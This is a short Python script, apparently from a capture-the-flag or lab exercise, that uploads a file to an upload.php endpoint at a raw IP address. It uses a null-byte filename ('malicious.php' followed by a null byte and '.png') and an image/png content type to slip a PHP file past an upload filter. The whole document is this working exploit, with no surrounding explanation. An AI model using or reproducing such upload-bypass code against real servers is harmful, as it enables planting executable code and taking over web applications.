import requests

url = "http://210.3.214.150:30548/upload.php"
files = {'myfile': ('malicious.php\x00.png', open('malicious.png', 'rb'), 'image/png')}
response = requests.post(url, files=files)

print(response.text)